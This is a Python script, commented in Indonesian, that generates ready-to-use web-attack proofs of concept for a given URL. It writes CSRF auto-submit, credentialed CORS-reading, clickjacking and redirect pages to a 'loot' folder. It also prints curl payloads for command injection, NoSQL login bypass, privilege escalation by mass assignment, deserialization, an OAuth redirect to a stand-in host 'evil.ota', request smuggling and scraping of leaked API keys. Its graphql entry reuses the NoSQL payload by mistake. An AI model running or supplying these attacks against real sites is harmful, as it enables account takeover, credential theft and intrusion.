#!/usr/bin/env python3
"""poc.py <teknik> <url> [param] [payload] -> PoC siap tempel (HTML atau curl)."""
import pathlib
import sys

tek, url = sys.argv[1], sys.argv[2]
par = sys.argv[3] if len(sys.argv) > 3 else ""
pay = sys.argv[4] if len(sys.argv) > 4 else ""
L = pathlib.Path("/tmp/wy/loot"); L.mkdir(parents=True, exist_ok=True)
f = L/f"poc-{tek}-{abs(hash(url)) % 9999}.html"

H = {
 "cors": f'''<!doctype html><meta charset=utf-8><title>CORS PoC</title>
<pre id=o>jalan...</pre>
<script>
fetch("{url}", {{credentials:"include"}})
 .then(async r => {{ document.getElementById("o").textContent =
   "status="+r.status+"\\nacao="+r.headers.get("access-control-allow-origin")+"\\n\\n"+(await r.text()).slice(0,800); }})
 .catch(e => document.getElementById("o").textContent = "GAGAL: "+e);
</script>''',
 "xssinject": f'''<!doctype html><meta charset=utf-8><title>XSS PoC</title>
<p>Payload: <code>{pay or "(lihat URL)"}</code></p>
<iframe src="{url}" style="width:100%;height:400px"></iframe>
<p>alert harus muncul di frame atas.</p>''',
 "csrf": f'''<!doctype html><meta charset=utf-8><title>CSRF PoC</title>
<form id=f method=POST action="{url}">{"".join(f'<input name="{k}" value="">' for k in par.split(",") if k)}</form>
<script>document.getElementById("f").submit()</script>''',
 "clickjack": f'''<!doctype html><meta charset=utf-8><title>Clickjacking PoC</title>
<style>iframe{{width:900px;height:600px;opacity:.55;position:absolute;top:0;left:0}}
b{{position:absolute;top:180px;left:260px;z-index:9;background:#f00;color:#fff;padding:4px}}</style>
<iframe src="{url}"></iframe><b>klik di sini</b>''',
 "redirect": f'''<!doctype html><meta charset=utf-8>
<meta http-equiv="refresh" content="0;url={url}">
<p>Redirect ke {url}</p>''',
}
PY = '{"username":{"$ne":null},"password":{"$ne":null}}'
GQ = '{"query":"{__schema{types{name}}}"}'
C2 = {
 "ssti": 'curl -sk "%s?q=%%7B%%7B7*7%%7D%%7D"' % url,
 "rce": 'curl -sk "%s?cmd=%%3Bid"' % url,
 "idor": 'curl -sk "%s?id=2"' % url,
 "nosql": ('curl -sk -X POST -H "Content-Type: application/json" --data-raw \'%s\' "%s"') % (PY, url),
 "graphql": ('curl -sk -X POST -H "Content-Type: application/json" --data-raw \'%s\' "%s"') % (PY, url),
 "massassign": 'curl -sk -X PATCH -H "Content-Type: application/json" --data-raw \'{"role":"admin"}\' "%s"' % url,
 "deser": 'curl -sk --data-urlencode \'data=a:1:{s:3:"ota";s:3:"yes";}\' "%s"' % url,
 "upload": 'curl -sk -F "file=@/tmp/wy/loot/p.png;type=image/png" "%s"' % url,
 "oauth": 'curl -sk -D - -o /dev/null "%s?redirect_uri=https://evil.ota/cb&client_id=ota"' % url,
 "method": 'curl -sk -i -X OPTIONS "%s"; curl -sk -i -X PUT -H "Content-Type: application/json" --data-raw \'{"ota":1}\' "%s"' % (url, url),
 "swagger": 'for p in /swagger.json /openapi.json /api-docs; do curl -sk "%s$p"; echo; done' % url,
 "api": 'curl -sk "%s"' % url,
 "secret": 'curl -sk "%s" | grep -oE "AKIA[0-9A-Z]{16}|ghp_[A-Za-z0-9]{36}|sk_live_[A-Za-z0-9]{20,}" | sort -u' % url,
 "cache": 'curl -sk -D - -o /dev/null "%s"; curl -sk -D - -o /dev/null "%s"' % (url, url),
 "token": 'curl -sk -D - -o /dev/null "%s" | grep -iE "set-cookie|authorization|eyJ"' % url,
 "proto": 'curl -sk "%s?__proto__[ota]=1"' % url,
 "race": 'for i in 1 2 3 4 5; do curl -sk -o /dev/null -X POST "%s" & done; wait' % url,
 "smuggle": 'curl -sk -i --http1.1 -H "Transfer-Encoding: chunked" --data-binary "0" "%s"' % url,
}
if tek in C2:
    print(C2[tek]); sys.exit(0)

if tek in H:
    f.write_text(H[tek]); print(f)
    sys.exit(0)

U = url.replace("FUZZ", pay) if "FUZZ" in url and pay else url
c = ["curl -sk -i"]
if tek == "upload": c += ["-F", f'file=@{L}/p.png;type=image/png']
if tek in ("nosql", "graphql", "xxe", "token"): c += ["-X", "POST", "-H", "Content-Type: application/json", "--data-raw", pay or '{"$ne":null}']
if tek == "api": c += ["-H", "X-Forwarded-For: 127.0.0.1"]
print(" ".join(c) + f' "{U}"')
